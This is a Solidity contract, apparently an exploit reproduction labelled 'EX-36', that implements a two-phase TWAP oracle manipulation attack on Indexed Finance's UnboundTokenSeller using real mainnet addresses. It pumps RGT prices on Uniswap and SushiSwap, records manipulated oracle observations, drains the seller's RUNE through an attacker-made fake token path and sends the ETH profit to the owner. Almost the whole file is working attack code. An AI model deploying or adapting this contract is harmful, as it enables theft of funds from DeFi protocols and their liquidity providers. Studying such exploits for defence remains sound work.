// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./Interfaces.sol";
import "./FakeToken.sol";

/// @title EX-36 Indexed Finance UnboundTokenSeller dual-venue TWAP attack
/// @notice Two-phase, permissionless TWAP manipulation:
///         Phase 1 (constructor, payable): wrap ETH, seed tiny RUNE, buy RGT on both
///         UniswapV2 and SushiSwap RGT/WETH pools in proportion to pool depth so both
///         venues print the same elevated price, then write permissionless oracle
///         observations for RGT and RUNE.
///         Phase 2 (execute, >=1200s later): deliver D RGT to the DEGEN pool through an
///         attacker-controlled RUNE/FAKE/RGT path, receive the seller's premium in
///         RUNE, unwind fake liquidity, and exit RUNE + leftover RGT on the deeper
///         SushiSwap liquidity.
/// @dev    Owner-only; no funds can be extracted by third parties. Includes recover().
contract IndexedFinanceTwapAttack {
    address public constant RUNE = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;
    address public constant RGT  = 0xD291E7a03283640FDc51b121aC401383A46cC623;
    address public constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address public constant UNI_FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address public constant UNI_ROUTER  = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address public constant SUSHI_ROUTER = 0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F;
    address public constant ORACLE  = 0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A;
    address public constant SELLER  = 0xBe54f877a0B4B85c01456af1ec95426C70925334;
    address public constant DEGEN   = 0x126c121f99e1E211dF2e5f8De2d96Fa36647c855;
    address public constant SUSHI_RGT_PAIR = 0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04;

    uint256 public constant TWAP_MIN = 1200;
    uint256 public constant TWAP_MAX = 172800;
    uint256 public constant RUNE_SEED_WETH = 1e12; // 0.000001 WETH
    uint256 public constant SEED_RATIO_BPS = 10500; // 1.05x D RGT seed

    address public immutable owner;
    uint256 public immutable preparedAt;
    uint256 public immutable wUniSpent;
    uint256 public immutable wSushiSpent;
    address public immutable fakePair1;
    address public immutable fakePair2;
    FakeToken public immutable fake;
    bool public executed;

    event Prepared(uint256 timestamp, uint256 wUni, uint256 wSushi, uint256 rgtBought, uint256 runeBought);
    event Executed(uint256 amountOutRgt, uint256 premiumRune, uint256 ethProfit);

    constructor(uint256 _wUni) payable {
        require(_wUni > 0, "WUNI=0");
        owner = msg.sender;

        // scale Sushi RGT buy to the live Sushi/Uniswap RGT/WETH depth ratio
        address uniRgtPair = IUniswapV2Factory(UNI_FACTORY).getPair(RGT, WETH);
        require(uniRgtPair != address(0), "no uni RGT pair");
        (address u0, uint112 ur0, uint112 ur1) = _pairInfo(uniRgtPair);
        uint256 uniWethRes = u0 == WETH ? uint256(ur0) : uint256(ur1);
        (address s0, uint112 sr0, uint112 sr1) = _pairInfo(SUSHI_RGT_PAIR);
        uint256 sushiWethRes = s0 == WETH ? uint256(sr0) : uint256(sr1);
        uint256 _wSushi = _wUni * sushiWethRes / uniWethRes;
        require(_wSushi > 0, "WSUSHI=0");
        require(msg.value == _wUni + _wSushi + RUNE_SEED_WETH, "BAD VALUE");
        wUniSpent = _wUni;
        wSushiSpent = _wSushi;

        // wrap + approvals
        IWETH(WETH).deposit{value: msg.value}();
        IERC20(WETH).approve(UNI_ROUTER, type(uint256).max);
        IERC20(WETH).approve(SUSHI_ROUTER, type(uint256).max);
        IERC20(RUNE).approve(UNI_ROUTER, type(uint256).max);
        IERC20(RUNE).approve(SUSHI_ROUTER, type(uint256).max);
        IERC20(RGT).approve(UNI_ROUTER, type(uint256).max);
        IERC20(RGT).approve(SUSHI_ROUTER, type(uint256).max);

        // 1) tiny RUNE seed so the fake path can be created
        uint256 runeBefore = IERC20(RUNE).balanceOf(address(this));
        _swapExact(UNI_ROUTER, RUNE_SEED_WETH, WETH, RUNE);
        uint256 runeBought = IERC20(RUNE).balanceOf(address(this)) - runeBefore;

        // 2) pump BOTH liquid RGT venues proportionally in the same transaction
        uint256 rgtBefore = IERC20(RGT).balanceOf(address(this));
        _swapExact(UNI_ROUTER, _wUni, WETH, RGT);
        _swapExact(SUSHI_ROUTER, _wSushi, WETH, RGT);
        uint256 rgtBought = IERC20(RGT).balanceOf(address(this)) - rgtBefore;
        require(rgtBought > 0, "NO RGT");

        // 3) permissionless oracle observations for RGT and RUNE
        bool okRune = IIndexedOracle(ORACLE).updatePrice(RUNE);
        bool okRgt = IIndexedOracle(ORACLE).updatePrice(RGT);
        require(okRune && okRgt, "ORACLE UPDATE FAILED");

        // 4) deploy attacker token + empty pairs (liquidity added in execute)
        fake = new FakeToken();
        fake.mint(address(this), 1e40);
        IUniswapV2Factory(UNI_FACTORY).createPair(RUNE, address(fake));
        IUniswapV2Factory(UNI_FACTORY).createPair(address(fake), RGT);
        fakePair1 = IUniswapV2Factory(UNI_FACTORY).getPair(RUNE, address(fake));
        fakePair2 = IUniswapV2Factory(UNI_FACTORY).getPair(address(fake), RGT);
        fake.approve(UNI_ROUTER, type(uint256).max);

        preparedAt = block.timestamp;
        emit Prepared(preparedAt, _wUni, _wSushi, rgtBought, runeBought);
    }

    /// @notice Phase 2: run the seller drain and exit everything to ETH to owner.
    /// @param amountOutRgt Exact RGT amount D delivered to the DEGEN pool. Must satisfy
    ///        seller.calcOutGivenIn(RGT,RUNE,D) <= sellerRUNE-1 and D*1.05 <= RGT held.
    function execute(uint256 amountOutRgt) external {
        require(msg.sender == owner, "ONLY_OWNER");
        require(!executed, "ALREADY_EXECUTED");
        require(block.timestamp >= preparedAt + TWAP_MIN, "TWAP_NOT_MATURE");
        require(block.timestamp <= preparedAt + TWAP_MAX, "TWAP_EXPIRED");
        require(amountOutRgt > 0, "D=0");

        uint256 sellerBal = IERC20(RUNE).balanceOf(SELLER);
        require(sellerBal > 1, "SELLER_EMPTY");
        uint256 maxIn = IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, amountOutRgt);
        require(maxIn <= sellerBal - 1, "MAX_IN_TOO_HIGH");
        uint256 rgtSeed = amountOutRgt * SEED_RATIO_BPS / 10000;
        if (rgtSeed <= amountOutRgt) rgtSeed = amountOutRgt + 1;
        require(IERC20(RGT).balanceOf(address(this)) >= rgtSeed, "INSUFFICIENT_RGT");

        executed = true;

        // seed attacker-controlled fake pairs
        IUniswapV2Router02(UNI_ROUTER).addLiquidity(
            RUNE, address(fake), 1e9, 1e30, 0, 0, address(this), block.timestamp
        );
        IUniswapV2Router02(UNI_ROUTER).addLiquidity(
            address(fake), RGT, 1e24, rgtSeed, 0, 0, address(this), block.timestamp
        );

        address[] memory path = new address[](3);
        path[0] = RUNE;
        path[1] = address(fake);
        path[2] = RGT;
        uint256 premiumRune = IUnboundTokenSeller(SELLER).executeSwapTokensForExactTokens(
            RUNE, RGT, amountOutRgt, path
        );

        // remove fake liquidity
        uint256 lp1 = IERC20(fakePair1).balanceOf(address(this));
        IERC20(fakePair1).approve(UNI_ROUTER, type(uint256).max);
        IUniswapV2Router02(UNI_ROUTER).removeLiquidity(
            RUNE, address(fake), lp1, 0, 0, address(this), block.timestamp
        );
        uint256 lp2 = IERC20(fakePair2).balanceOf(address(this));
        IERC20(fakePair2).approve(UNI_ROUTER, type(uint256).max);
        IUniswapV2Router02(UNI_ROUTER).removeLiquidity(
            address(fake), RGT, lp2, 0, 0, address(this), block.timestamp
        );

        // exit RUNE on deeper SushiSwap RUNE/WETH pair
        uint256 runeBal = IERC20(RUNE).balanceOf(address(this));
        if (runeBal > 0) _swapExact(SUSHI_ROUTER, runeBal, RUNE, WETH);

        // exit leftover RGT across both RGT pools pro-rata to current reserves
        uint256 rgtBal = IERC20(RGT).balanceOf(address(this));
        if (rgtBal > 0) {
            address uniRgtPair = IUniswapV2Factory(UNI_FACTORY).getPair(RGT, WETH);
            (address u0, uint112 ur0, uint112 ur1) = _pairInfo(uniRgtPair);
            (address s0, uint112 sr0, uint112 sr1) = _pairInfo(SUSHI_RGT_PAIR);
            uint256 uniRgtRes = u0 == WETH ? uint256(ur1) : uint256(ur0);
            uint256 sushiRgtRes = s0 == WETH ? uint256(sr1) : uint256(sr0);
            uint256 uniPart = rgtBal * uniRgtRes / (uniRgtRes + sushiRgtRes);
            uint256 sushiPart = rgtBal - uniPart;
            if (uniPart > 0) _swapExact(UNI_ROUTER, uniPart, RGT, WETH);
            if (sushiPart > 0) _swapExact(SUSHI_ROUTER, sushiPart, RGT, WETH);
        }

        // unwrap WETH and send all ETH to owner
        uint256 wbal = IERC20(WETH).balanceOf(address(this));
        if (wbal > 0) IWETH(WETH).withdraw(wbal);
        uint256 ethBal = address(this).balance;
        (bool ok, ) = payable(owner).call{value: ethBal}("");
        require(ok, "ETH SEND FAILED");
        emit Executed(amountOutRgt, premiumRune, ethBal);
    }

    /// @notice Emergency recovery (owner only): returns all held tokens/ETH. Does not undo
    ///         phase-1 trades; used if the 20-min TWAP window is missed or a phase-2 leg fails.
    function recover() external {
        require(msg.sender == owner, "ONLY_OWNER");
        executed = true;
        uint256 rgtBal = IERC20(RGT).balanceOf(address(this));
        if (rgtBal > 0) IERC20(RGT).transfer(owner, rgtBal);
        uint256 runeBal = IERC20(RUNE).balanceOf(address(this));
        if (runeBal > 0) IERC20(RUNE).transfer(owner, runeBal);
        uint256 wbal = IERC20(WETH).balanceOf(address(this));
        if (wbal > 0) IWETH(WETH).withdraw(wbal);
        uint256 ethBal = address(this).balance;
        if (ethBal > 0) {
            (bool ok, ) = payable(owner).call{value: ethBal}("");
            require(ok, "ETH SEND FAILED");
        }
    }

    function _pairInfo(address pair) internal view returns (address t0, uint112 r0, uint112 r1) {
        t0 = IUniswapV2Pair(pair).token0();
        (r0, r1, ) = IUniswapV2Pair(pair).getReserves();
    }

    function _swapExact(address router, uint256 amountIn, address inTok, address outTok) internal returns (uint256 out) {
        address[] memory p = new address[](2);
        p[0] = inTok;
        p[1] = outTok;
        uint256[] memory amounts = IUniswapV2Router02(router).swapExactTokensForTokens(
            amountIn, 0, p, address(this), block.timestamp
        );
        out = amounts[amounts.length - 1];
    }

    receive() external payable {}
}
